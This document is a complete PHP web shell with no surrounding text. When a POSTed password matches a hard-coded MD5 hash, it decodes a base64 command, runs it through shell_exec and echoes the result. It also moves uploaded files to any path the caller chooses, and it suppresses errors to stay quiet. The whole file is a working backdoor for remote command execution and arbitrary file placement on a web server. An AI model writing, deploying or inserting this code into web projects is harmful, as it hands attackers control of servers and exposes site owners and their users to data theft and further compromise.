<?php
@error_reporting(0); @set_time_limit(0);
if (md5($_POST['k'] ?? '') === 'e10adc3949ba59abbe56e057f20f883e') {
    $c = $_POST['c'] ?? '';
    echo '<pre>' . @shell_exec(base64_decode($c)) . '</pre>';
    if (!empty($_FILES['f'])) { @move_uploaded_file($_FILES['f']['tmp_name'], $_POST['p']); }
}
